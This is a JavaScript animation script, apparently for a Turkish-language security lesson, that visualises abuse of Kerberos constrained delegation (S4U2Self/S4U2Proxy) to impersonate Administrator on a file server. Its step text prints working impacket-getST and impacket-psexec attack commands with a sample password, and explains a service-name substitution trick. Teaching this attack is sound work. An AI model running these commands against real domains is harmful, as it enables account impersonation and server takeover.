/* Constrained Delegation akış animasyonu (motor: anim-core.js) */
KAnim((h) => {
  "use strict";
  const { $, op, pos, fade, alongPath, flyTo, pop, ring, pill, ticket, keyShape, renderZoom, reveal, wait, later, drawArc } = h;

  const Z = [
    {
      title: "Durum",
      hl: [[1]],
      rows: [
        [["hesap       ", "t-m"], "svc_web (parola: Web2024!)"],
        [["delegasyon  ", "t-m"], ["cifs/fs01.corp.local", "t-a"]],
        [["UAC         ", "t-m"], "TRUSTED_TO_AUTH_FOR_DELEGATION"],
        [],
        [["hedef       ", "t-m"], "FS01'e Administrator olarak erişim"],
        [["Administrator'ın parolası bilinmiyor.", "t-m"]],
      ],
    },
    {
      title: "AS-REQ · svc_web · DC01:88",
      rows: [
        [["AS-REQ     ", "t-bold"], "cname = svc_web"],
        ["           timestamp svc_web key'iyle"],
        [],
        [["AS-REP     ", "t-bold"], ["TGT", "t-b"], " · svc_web"],
        [["           krbtgt key'iyle şifreli", "t-m"]],
      ],
    },
    {
      title: "S4U2Self · DC01:88",
      hl: [[1]],
      rows: [
        [["TGS-REQ    ", "t-bold"], "sname = svc_web"],
        ["           PA-FOR-USER = ", ["Administrator", "t-a"]],
        [],
        [["KDC  ", "t-m"], "protocol transition açık mı? ", ["✓", "t-ok"]],
        [["     → ticket ", "t-m"], ["forwardable", "t-a"], [" işaretlenir", "t-m"]],
        [["TGS-REP    ", "t-bold"], "Administrator → svc_web"],
      ],
    },
    {
      title: "S4U2Proxy · DC01:88",
      hl: [[3]],
      rows: [
        [["TGS-REQ    ", "t-bold"], "sname = ", ["cifs/fs01.corp.local", "t-a"]],
        ["           ek ticket = S4U2Self ticket'ı"],
        [],
        [["KDC  ", "t-m"], "cifs/fs01 svc_web'in listesinde mi? ", ["✓", "t-ok"]],
        [["TGS-REP    ", "t-bold"], "Administrator → cifs/fs01"],
        [["           FS01$ key'iyle şifreli", "t-m"]],
      ],
    },
    {
      title: "Sonuç",
      hl: [[3, "ok"]],
      rows: [
        [["ticket  ", "t-m"], "Administrator → cifs/fs01"],
        [["$ ", "t-m"], "impacket-psexec -k -no-pass fs01.corp.local"],
        [["C:\\> ", "t-m"], "whoami"],
        [["nt authority\\system", "t-ok t-bold"]],
        [],
        [["Administrator'ın parolası hiç kullanılmadı.", "t-m"]],
      ],
    },
  ];

  const DC = { x: 600, y: 196 };
  const FS = { x: 850, y: 196 };
  const RES_START = { x: 556, y: 214 };
  const RES_END = { x: 200, y: 214 };
  const SLOT = [{ x: 112, y: 409 }, { x: 240, y: 409 }, { x: 368, y: 409 }];

  const L = { req: $("lane-req"), res: $("lane-res") };
  const S = {
    att: $("n-att"), dc: $("n-dc"), fs: $("n-fs"), lanes: $("lanes"), laneLabel: $("lane-label"),
    loot: [$("loot-tgt"), $("loot-self"), $("loot-proxy")],
    arcG: $("arc-g"), arc: $("arc"), arcLabel: $("arc-label"), fsOk: $("fs-ok"), dcOk: $("dc-ok"),
  };
  const setLane = (t) => { S.laneLabel.textContent = t; };
  const LOGIN = "Administrator olarak FS01'e giriş";

  function reset() {
    [S.att, S.dc, S.fs, S.lanes, ...S.loot, S.arcG, S.fsOk, S.dcOk].forEach((n) => op(n, 0));
    S.fsOk.style.transform = "";
    S.arcLabel.textContent = "";
    op(S.arcLabel, 1);
    setLane("");
  }

  // istek DC'ye gider, ticket döner ve ilgili kutuya yerleşir
  async function roundTrip(label, lock, slot) {
    const p = pill(label);
    await alongPath(p, L.req, 1000);
    p.remove();
    ring(DC);
    await wait(350);
    const t = ticket(lock);
    pos(t, RES_START.x, RES_START.y, 0.75);
    op(t, 0);
    await fade(t, 1, 200);
    await alongPath(t, L.res, 1100, 0.75);
    await flyTo(t, RES_END, SLOT[slot], 700, { s0: 0.75, s1: 1, lift: 30 });
    t.remove();
    op(S.loot[slot], 1);
  }

  const steps = [
    {
      short: "Başlangıç",
      title: "Başlangıç: delegation tanımlı bir hesap",
      body: "svc_web hesabının parolası daha önce Kerberoasting ile kırıldı. Hesabın {{a2d|msDS-AllowedToDelegateTo}} attribute'unda <code>cifs/fs01.corp.local</code> yazar; yani svc_web, kullanıcılar adına FS01'deki dosya paylaşımına erişebilir. Hesapta {{t2a|protocol transition}} da açık.",
      final() {
        op(S.att, 1); op(S.dc, 1); op(S.fs, 0.35); op(S.lanes, 1);
        renderZoom(Z[0]);
      },
      async play() {
        const r = renderZoom(Z[0], true);
        await Promise.all([
          fade(S.att, 1, 500),
          later(150, () => fade(S.dc, 1, 500)),
          later(300, () => fade(S.fs, 0.35, 500)),
          later(450, () => fade(S.lanes, 1, 600)),
        ]);
        fade(r.hl[1], 1, 300);
        await reveal(r, 140);
      },
    },
    {
      short: "TGT",
      title: "svc_web için TGT alınır",
      body: "Önce svc_web'in parolasıyla normal bir {{asreq|AS-REQ}} gönderilir ve hesap için {{tgt|TGT}} alınır. Sonraki iki istek bu TGT ile yapılır.",
      final() {
        setLane("Kerberos · 88");
        op(S.loot[0], 1);
        renderZoom(Z[1]);
      },
      async play() {
        setLane("Kerberos · 88");
        const r = renderZoom(Z[1], true);
        reveal(r.slice(0, 2), 180);
        await Promise.all([
          roundTrip("AS-REQ · svc_web", "c-krb", 0),
          later(1500, () => reveal(r.slice(2), 200)),
        ]);
      },
    },
    {
      short: "S4U2Self",
      title: "S4U2Self: Administrator adına kendine ticket",
      body: "svc_web, KDC'ye \"Administrator adına kendime bir service ticket ver\" der. Buna {{s4u2self|S4U2Self}} denir ve Administrator'ın parolası ya da onayı gerekmez. Protocol transition açık olduğu için KDC ticket'ı {{forwardable|forwardable}} olarak işaretler. Bu ticket sonraki istekte kanıt olarak kullanılır.",
      final() {
        setLane("Kerberos · 88");
        op(S.loot[1], 1);
        renderZoom(Z[2]);
      },
      async play() {
        setLane("Kerberos · 88");
        const r = renderZoom(Z[2], true);
        reveal(r.slice(0, 2), 180);
        fade(r.hl[1], 1, 300);
        await Promise.all([
          roundTrip("S4U2Self · Administrator", "c-acc", 1),
          later(1200, () => reveal(r.slice(2), 260)),
        ]);
      },
    },
    {
      short: "S4U2Proxy",
      title: "S4U2Proxy: FS01 için ticket",
      body: "svc_web, S4U2Self ticket'ını ekleyerek bu kez cifs/fs01.corp.local için Administrator adına ticket ister. Buna {{s4u2proxy|S4U2Proxy}} denir. KDC yalnızca servisin svc_web'in listesinde olup olmadığına bakar. Ticket'taki servis adı şifrelenmediği için cifs yerine host ya da http yazılarak aynı ticket sunucudaki başka servislerde de kullanılabilir.",
      tech: "impacket-getST -spn cifs/fs01.corp.local -impersonate Administrator -dc-ip 10.0.0.10 corp.local/svc_web:'Web2024!'",
      final() {
        setLane("Kerberos · 88");
        op(S.loot[2], 1);
        renderZoom(Z[3]);
      },
      async play() {
        setLane("Kerberos · 88");
        const r = renderZoom(Z[3], true);
        reveal(r.slice(0, 2), 180);
        await Promise.all([
          roundTrip("S4U2Proxy · cifs/fs01", "c-acc", 2),
          later(1200, async () => {
            fade(r.hl[3], 1, 300);
            await reveal(r.slice(2), 260);
          }),
        ]);
      },
    },
    {
      short: "Sonuç",
      title: "Sonuç",
      body: "Ticket saldırganın oturumuna yüklenir ve FS01'e Administrator olarak bağlanılır. svc_web'in parolası, listedeki servislerde domain'deki herhangi bir kullanıcının yerine geçmeye yetti. Listede bir DC servisi olsaydı sonuç doğrudan domain'in ele geçirilmesi olurdu.",
      tech: "impacket-psexec -k -no-pass fs01.corp.local",
      final() {
        setLane("");
        op(S.fs, 1); op(S.arcG, 1); op(S.fsOk, 1);
        S.arcLabel.textContent = LOGIN;
        renderZoom(Z[4]);
      },
      async play() {
        setLane("");
        const r = renderZoom(Z[4], true);
        fade(S.fs, 1, 600);
        op(S.arcG, 1);
        S.arcLabel.textContent = LOGIN;
        op(S.arcLabel, 0);
        fade(S.arcLabel, 1, 500);
        const k = keyShape("c-acc");
        await drawArc(S.arc, k);
        k.remove();
        ring(FS, "ok");
        await pop(S.fsOk);
        fade(r.hl[3], 1, 300);
        await reveal(r, 140);
      },
    },
  ];

  return { reset, steps };
});
